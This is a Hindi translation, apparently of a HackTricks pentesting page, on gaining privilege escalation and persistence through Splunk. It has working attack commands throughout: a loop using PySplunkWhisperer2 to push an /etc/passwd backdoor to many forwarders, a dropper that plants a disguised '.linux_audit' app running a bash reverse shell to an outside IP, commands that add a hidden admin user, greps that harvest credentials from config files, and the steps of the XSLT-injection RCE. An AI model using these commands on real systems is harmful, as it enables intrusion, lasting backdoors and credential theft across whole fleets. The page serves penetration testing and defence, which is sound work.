# <span class="translation-source-anchor" id="splunk-lpe-and-persistence"></span>Splunk LPE और पर्सिस्टेंस

{{#include ../../banners/hacktricks-training.md}}

यदि किसी मशीन की **जाँच** **आंतरिक रूप से** या **बाहरी रूप से** करते समय आपको **Splunk चलता हुआ** मिले (आमतौर पर वेब UI के लिए **8000** और मैनेजमेंट API के लिए **8089** ), तो मान्य क्रेडेंशियल को अक्सर ऐप इंस्टॉल करके **कोड निष्पादन** में बदला जा सकता है, स्क्रिप्टेड इनपुट या मैनेजमेंट कार्रवाइयों के ज़रिए।<sup>[[1]](#references)[[5]](#references)[[6]](#references)[[10]](#references)</sup> यदि Splunk **root** के रूप में चल रहा है, तो इससे अक्सर तुरंत **विशेषाधिकार वृद्धि** हो जाती है।<sup>[[1]](#references)</sup>

यदि आपको केवल सामान्य रिमोट अटैक सरफेस, गणना या ऐप-अपलोड RCE पथ चाहिए, तो देखें:

{{#ref}}
../../network-services-pentesting/8089-splunkd.md
{{#endref}}

यदि आप **पहले से root हैं** और Splunk सेवा केवल localhost पर सुनने के लिए सीमित नहीं है, तो आप **Splunk पासवर्ड हैश** भी चुरा सकते हैं, **एन्क्रिप्टेड सीक्रेट** पुनः प्राप्त कर सकते हैं, या स्थानीय रूप से अथवा कई फ़ॉरवर्डर पर पर्सिस्टेंस बनाए रखने के लिए **दुर्भावनापूर्ण ऐप** भेज सकते हैं।<sup>[[7]](#references)[[8]](#references)[[11]](#references)</sup>

## <span class="translation-source-anchor" id="interesting-local-files"></span>दिलचस्प स्थानीय फ़ाइलें

Splunk या Splunk Universal Forwarder चलाने वाले होस्ट पर पहुँचने पर, आमतौर पर ये सबसे दिलचस्प पथ होते हैं:<sup>[[7]](#references)[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

```bash
export SPLUNK_HOME=/opt/splunk
[ -d /opt/splunkforwarder ] && export SPLUNK_HOME=/opt/splunkforwarder

find "$SPLUNK_HOME/etc" -maxdepth 4 \( -name passwd -o -name authentication.conf -o -name user-seed.conf -o -name inputs.conf -o -name app.conf -o -name serverclass.conf -o -name outputs.conf -o -name splunk.secret \) 2>/dev/null

grep -RniE 'pass4SymmKey|sslPassword|bindDNPassword|clear_password|token' "$SPLUNK_HOME/etc" 2>/dev/null
```

महत्वपूर्ण आर्टिफ़ैक्ट:

- **`$SPLUNK_HOME/etc/passwd`**: स्थानीय Splunk उपयोगकर्ता और पासवर्ड हैश।<sup>[[7]](#references)</sup>
- **`$SPLUNK_HOME/etc/auth/splunk.secret`**: Splunk द्वारा कई `.conf` फ़ाइलों में संग्रहीत सीक्रेट एन्क्रिप्ट करने के लिए इस्तेमाल की जाने वाली कुंजी।<sup>[[8]](#references)</sup>
- **`$SPLUNK_HOME/etc/system/local/user-seed.conf`**: शुरुआती एडमिन बूटस्ट्रैप फ़ाइल; गोल्ड इमेज और प्रोविज़निंग की गलतियों में उपयोगी। यदि `etc/passwd` पहले से मौजूद हो, तो इसे अनदेखा किया जाता है।<sup>[[9]](#references)</sup>
- **`$SPLUNK_HOME/etc/apps/*/{default,local}/inputs.conf`**: यहाँ आमतौर पर स्क्रिप्टेड इनपुट सक्षम किए जाते हैं।<sup>[[10]](#references)</sup>
- **`$SPLUNK_HOME/etc/deployment-apps/`** या **`$SPLUNK_HOME/etc/apps/`**: पर्सिस्टेंट ऐप छिपाने या पहले से वितरित की जा रही चीज़ों की समीक्षा करने के लिए अच्छी जगहें।<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="splunk-universal-forwarder-agent-exploit-summary"></span>Splunk Universal Forwarder एजेंट एक्सप्लॉइट का सारांश

अधिक जानकारी के लिए [https://eapolsniper.github.io/2020/08/14/Abusing-Splunk-Forwarders-For-RCE-And-Persistence/](https://eapolsniper.github.io/2020/08/14/Abusing-Splunk-Forwarders-For-RCE-And-Persistence/) देखें। यह केवल एक सारांश है।<sup>[[1]](#references)</sup>

**एक्सप्लॉइट का अवलोकन:**
Splunk Universal Forwarder (UF) को निशाना बनाने वाला एक एक्सप्लॉइट, **एजेंट पासवर्ड** वाले हमलावरों को एजेंट चलाने वाले सिस्टम पर मनमाना कोड निष्पादित करने देता है, जिससे संभावित रूप से वातावरण का बड़ा हिस्सा समझौता हो सकता है।<sup>[[1]](#references)</sup>

**यह काम क्यों करता है:**

- UF मैनेजमेंट सेवा आमतौर पर **TCP 8089** पर उजागर होती है।<sup>[[6]](#references)</sup>
- हमलावर API में प्रमाणित होकर फ़ॉरवर्डर को **दुर्भावनापूर्ण ऐप बंडल** इंस्टॉल करने का निर्देश दे सकते हैं।<sup>[[1]](#references)[[5]](#references)</sup>
- इसी तकनीक का इस्तेमाल स्थानीय स्तर पर **LPE** या दूरस्थ रूप से **RCE** के लिए किया जा सकता है।<sup>[[5]](#references)</sup>
- **SplunkWhisperer2** जैसे सार्वजनिक टूलिंग ऐप बंडल अपने आप बनाते हैं और Linux लक्ष्यों के लिए पेलोड को अनुकूलित कर सकते हैं।<sup>[[5]](#references)</sup>

**पासवर्ड पुनः प्राप्त करने के सामान्य तरीके:**

- दस्तावेज़ों, स्क्रिप्ट, शेयरों या डिप्लॉयमेंट ऑटोमेशन में स्पष्ट-पाठ क्रेडेंशियल।<sup>[[1]](#references)</sup>
- `$SPLUNK_HOME/etc/passwd` के अंदर पासवर्ड हैश, जिनके बाद ऑफ़लाइन क्रैकिंग की जाती है।<sup>[[1]](#references)[[7]](#references)</sup>
- गोल्डन इमेज या प्रोविज़निंग के बचे हुए अवशेष, जैसे `user-seed.conf`।<sup>[[1]](#references)[[9]](#references)</sup>

**प्रभाव:**

- हर समझौता किए गए होस्ट पर SYSTEM/root-स्तर का कोड निष्पादन।<sup>[[1]](#references)</sup>
- स्थायी ऐप्स, बैकडोर या रैनसमवेयर की तैनाती।<sup>[[1]](#references)</sup>
- डेटा फ़ॉरवर्ड किए जाने से पहले टेलीमेट्री को अक्षम करना या उसके साथ छेड़छाड़ करना।<sup>[[1]](#references)</sup>

**शोषण के लिए उदाहरण कमांड:**

मूल रिपोर्ट में कई फ़ॉरवर्डर्स को पेलोड भेजने के लिए निम्नलिखित लूप दिखाया गया है।<sup>[[1]](#references)</sup>

```bash
for i in `cat ip.txt`; do python PySplunkWhisperer2_remote.py --host $i --port 8089 --username admin --password "12345678" --payload "echo 'attacker007:x:1003:1003::/home/:/bin/bash' >> /etc/passwd" --lhost 192.168.42.51;done
```

**उपयोग किए जा सकने वाले सार्वजनिक एक्सप्लॉइट:**

- [https://github.com/cnotin/SplunkWhisperer2/tree/master/PySplunkWhisperer2](https://github.com/cnotin/SplunkWhisperer2/tree/master/PySplunkWhisperer2)
- [https://www.exploit-db.com/exploits/46238](https://www.exploit-db.com/exploits/46238)
- [https://www.exploit-db.com/exploits/46487](https://www.exploit-db.com/exploits/46487)

## <span class="translation-source-anchor" id="persistence-via-scripted-inputs-or-malicious-apps"></span>स्क्रिप्टेड इनपुट या दुर्भावनापूर्ण ऐप्स के ज़रिए स्थायित्व

यदि आपके पास `root`/`splunk` के रूप में **फ़ाइल सिस्टम पर लिखने की पहुँच** है, या ऐप्स इंस्टॉल करने की प्रमाणित पहुँच है, तो स्थायित्व बनाए रखने का एक बेहद विश्वसनीय तरीका है **कस्टम ऐप** डालना, जिसमें **स्क्रिप्टेड इनपुट** हो।<sup>[[2]](#references)[[5]](#references)[[10]](#references)</sup> Splunk के अपने दस्तावेज़ के अनुसार, स्क्रिप्टेड इनपुट ऐप डायरेक्टरी में होने चाहिए और `inputs.conf` से सक्षम किए जाने चाहिए।<sup>[[10]](#references)</sup>

सामान्य सेटअप:

```bash
/opt/splunk/etc/apps/.linux_audit/
├── bin/check.sh
└── default/inputs.conf
```

न्यूनतम `inputs.conf`:<sup>[[10]](#references)</sup>

```ini
[script://$SPLUNK_HOME/etc/apps/.linux_audit/bin/check.sh]
disabled = 0
interval = 60
sourcetype = auditd
```

त्वरित Linux ड्रॉपर (दस्तावेज़ में बताए गए ऐप लेआउट का उपयोग करके):<sup>[[10]](#references)</sup>

```bash
APP="$SPLUNK_HOME/etc/apps/.linux_audit"
mkdir -p "$APP/bin" "$APP/default"
printf '#!/bin/bash\nbash -c "bash -i >& /dev/tcp/10.10.14.7/4444 0>&1"\n' > "$APP/bin/check.sh"
printf '[script://$SPLUNK_HOME/etc/apps/.linux_audit/bin/check.sh]\ndisabled = 0\ninterval = 60\n' > "$APP/default/inputs.conf"
chmod +x "$APP/bin/check.sh"
"$SPLUNK_HOME/bin/splunk" restart
```

Notes:

- **यूनिवर्सल फ़ॉरवर्डर** पर भी यही तरीका `/opt/splunkforwarder/etc/apps/` का उपयोग करके काम करता है।<sup>[[2]](#references)[[10]](#references)</sup>
- हमलावर अक्सर स्पष्ट रूप से दुर्भावनापूर्ण ऐप बनाने के बजाय किसी वैध ऐड-ऑन में बदलाव करके उसमें घुलमिल जाते हैं।<sup>[[2]](#references)</sup>
- **डिप्लॉयमेंट सर्वर** पर `deployment-apps/` के अंदर दुर्भावनापूर्ण ऐप रखना **पूरे फ़्लीट में स्थायित्व** का कारण बनता है, क्योंकि फ़ॉरवर्डर्स अपडेट के लिए जाँच करते हैं, अपडेट किए गए ऐप डाउनलोड करते हैं और उन्हें लागू करने के लिए अक्सर रीस्टार्ट होते हैं।<sup>[[11]](#references)[[12]](#references)</sup>

## <span class="translation-source-anchor" id="credential-theft-and-admin-takeover"></span>क्रेडेंशियल चोरी और एडमिन पर कब्ज़ा

यदि आप Splunk की स्थानीय फ़ाइलें पढ़ सकते हैं, तो आम तौर पर दो अच्छे लक्ष्य होते हैं: **Splunk एडमिन पहुँच** हासिल करना और **एन्क्रिप्ट किए गए सेवा क्रेडेंशियल** हासिल करना।<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="password-hashes-and-local-users"></span>पासवर्ड हैश और स्थानीय उपयोगकर्ता

Splunk स्थानीय प्रमाणीकरण डेटा को `etc/passwd` में संग्रहीत करता है। डिप्लॉयमेंट के आधार पर, उस फ़ाइल को क्रैक करने से वेब UI और प्रबंधन API के लिए काम करने वाले क्रेडेंशियल मिल सकते हैं।<sup>[[1]](#references)[[7]](#references)</sup>

यदि आपके पास पहले से वैध **एडमिन** क्रेडेंशियल हैं और Splunk अपने **नेटिव** प्रमाणीकरण बैकएंड का उपयोग करता है, तो CLI का इस्तेमाल ही स्थायित्व बनाए रखने के लिए किया जा सकता है।<sup>[[13]](#references)</sup>

```bash
"$SPLUNK_HOME/bin/splunk" edit user admin -password 'Winter2026!' -auth admin:'OldPassword!'
"$SPLUNK_HOME/bin/splunk" add user svc_backup -password 'Winter2026!' -role admin -auth admin:'OldPassword!'
```

### <span class="translation-source-anchor" id="splunksecret-and-encrypted-values"></span>`splunk.secret` और एन्क्रिप्टेड मान

Splunk कई कॉन्फ़िगरेशन फ़ाइलों में संग्रहीत संवेदनशील मानों की सुरक्षा के लिए `etc/auth/splunk.secret` का उपयोग करता है। यदि आप **secret** और संबंधित **`.conf` फ़ाइलें**—दोनों चुरा सकते हैं, तो अक्सर इन मानों को पुनर्प्राप्त या फिर से इस्तेमाल कर सकते हैं:<sup>[[8]](#references)</sup>

- फ़ॉरवर्डर/इंडेक्सर के साझा सीक्रेट, जैसे `pass4SymmKey`
- TLS निजी-कुंजी के पासवर्ड, जैसे `sslPassword`
- LDAP बाइंड क्रेडेंशियल, जैसे `bindDNPassword`

इससे **लैटरल मूवमेंट** में मदद मिल सकती है, भले ही Splunk एडमिन पासवर्ड को क्रैक करना संभव न हो।<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="user-seedconf-abuse"></span>`user-seed.conf` का दुरुपयोग

`user-seed.conf` का उपयोग केवल पहली बार शुरू होने पर या जब `etc/passwd` मौजूद न हो, तभी होता है। इसलिए लाइव मशीन पर यह कम उपयोगी है, लेकिन इन स्थितियों में बहुत दिलचस्प है:<sup>[[9]](#references)</sup>

- समझौता किए गए इंस्टॉलेशन टेम्पलेट
- कंटेनर इमेज
- बिना निगरानी वाली प्रोविज़निंग वर्कफ़्लो
- ऐसे उपकरण, जहाँ Splunk अपने-आप फिर से इनिशियलाइज़ होता है

ऐसे मामलों में, `splunk hash-passwd` से बनाया गया `HASHED_PASSWORD` डालने से री-डिप्लॉयमेंट के बाद एडमिन पहुँच वापस पाने का एक गुप्त तरीका मिल जाता है।<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="abusing-splunk-queries"></span>Splunk क्वेरी का दुरुपयोग

अधिक जानकारी के लिए देखें [https://blog.hrncirik.net/cve-2023-46214-analysis](https://blog.hrncirik.net/cve-2023-46214-analysis)।<sup>[[3]](#references)[[4]](#references)</sup>

हाल की एक उपयोगी तकनीक में Splunk Enterprise के असुरक्षित संस्करणों में **उपयोगकर्ता-प्रदत्त XSLT** का दुरुपयोग करके कम विशेषाधिकार वाले प्रमाणित खाते को `splunk` उपयोगकर्ता के रूप में **OS कमांड निष्पादन** तक पहुँचाया जाता है।<sup>[[3]](#references)[[4]](#references)</sup>

उच्च-स्तरीय प्रवाह:<sup>[[3]](#references)[[4]](#references)</sup>

1. Splunk में प्रमाणित करें।
2. पूर्वावलोकन/अपलोड फ़ंक्शन के माध्यम से एक दुर्भावनापूर्ण **XSL** फ़ाइल अपलोड करें।
3. Splunk से **dispatch** डायरेक्टरी में अपलोड की गई स्टाइलशीट के साथ खोज परिणाम रेंडर करवाएँ।
4. फ़ाइल लिखने या Splunk की खोज पाइपलाइन के ज़रिए निष्पादन शुरू करने के लिए XSLT पेलोड का उपयोग करें (उदाहरण के लिए, `runshellscript` जैसी आंतरिक कार्यक्षमता तक पहुँचकर)।

हमले के दृष्टिकोण से अहम बात यह है कि इस तरीके से **ऐप अपलोड किए बिना, प्रमाणीकरण के बाद RCE** मिलता है। Linux पर इससे आमतौर पर **`splunk`** खाते तक पहुँच मिलती है। यह फिर भी मूल्यवान है, क्योंकि उस उपयोगकर्ता के पास अक्सर एप्लिकेशन ट्री का स्वामित्व होता है, वह सीक्रेट पढ़ सकता है और ऐसी स्थायी ऐप इंस्टॉल कर सकता है जो शेल खोने के बाद भी बनी रहती हैं।<sup>[[3]](#references)[[4]](#references)</sup>

एक प्रतिनिधि पथ, जिसका शोषण के दौरान उपयोग किया जाता है:<sup>[[4]](#references)</sup>

```text
/opt/splunk/var/run/splunk/dispatch/<sid>/shell.xsl
```

यदि Splunk बहुत अधिक विशेषाधिकारों के साथ चल रहा है, या यदि `splunk` उपयोगकर्ता को खतरनाक स्क्रिप्ट, लिखने योग्य सेवा यूनिट या खराब `sudo` नियमों तक पहुँच है, तो इससे एक साफ़ **LPE** श्रृंखला बन जाती है।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [RCE और स्थायित्व के लिए Splunk फ़ॉरवर्डर का दुरुपयोग](https://eapolsniper.github.io/2020/08/14/Abusing-Splunk-Forwarders-For-RCE-And-Persistence/)
- [2] [TraitorWare से सावधान: स्थायित्व के लिए Splunk का उपयोग](https://www.huntress.com/blog/beware-of-traitorware-using-splunk-for-persistence)
- [3] [Splunk सुरक्षा सलाह SVD-2023-1104 – XSLT इंजेक्शन RCE (CVE-2023-46214)](https://advisory.splunk.com/advisories/SVD-2023-1104)
- [4] [CVE-2023-46214 विश्लेषण: Splunk XSLT इंजेक्शन RCE](https://blog.hrncirik.net/cve-2023-46214-analysis)
- [5] [SplunkWhisperer2/PySplunkWhisperer2](https://github.com/cnotin/SplunkWhisperer2/tree/master/PySplunkWhisperer2)
- [6] [डिफ़ॉल्ट मान बदलें](https://help.splunk.com/en/splunk-enterprise/administer/admin-manual/10.2/start-splunk-enterprise-and-perform-initial-tasks/change-default-values)
- [7] [authentication.conf](https://help.splunk.com/en/splunk-enterprise/administer/admin-manual/10.4/configuration-file-reference/10.4.0-configuration-file-reference/authentication.conf)
- [8] [कई सर्वरों पर सुरक्षित पासवर्ड लागू करें](https://help.splunk.com/en/splunk-enterprise/administer/manage-users-and-security/10.4/install-splunk-enterprise-securely/deploy-secure-passwords-across-multiple-servers)
- [9] [user-seed.conf](https://help.splunk.com/en/splunk-enterprise/administer/admin-manual/9.2/configuration-file-reference/9.2.6-configuration-file-reference/user-seed.conf)
- [10] [स्क्रिप्टेड इनपुट सेट अप करना](https://help.splunk.com/en/splunk-enterprise/developing-views-and-apps-for-splunk-web/10.0/build-scripted-inputs/setting-up-a-scripted-input)
- [11] [डिप्लॉयमेंट ऐप बनाएँ](https://help.splunk.com/splunk-enterprise/administer/update-your-deployment/9.4/configure-the-deployment-system/create-deployment-apps)
- [12] [डिप्लॉयमेंट अपडेट कैसे होते हैं](https://help.splunk.com/en/splunk-enterprise/administer/update-your-deployment/9.2/deployment-server-and-forwarder-management/how-deployment-updates-happen)
- [13] [CLI से उपयोगकर्ताओं को कॉन्फ़िगर करें](https://help.splunk.com/en/splunk-enterprise/administer/manage-users-and-security/9.4/perform-advanced-user-and-role-management-in-splunk-enterprise/configure-users-with-the-cli)

{{#include ../../banners/hacktricks-training.md}}
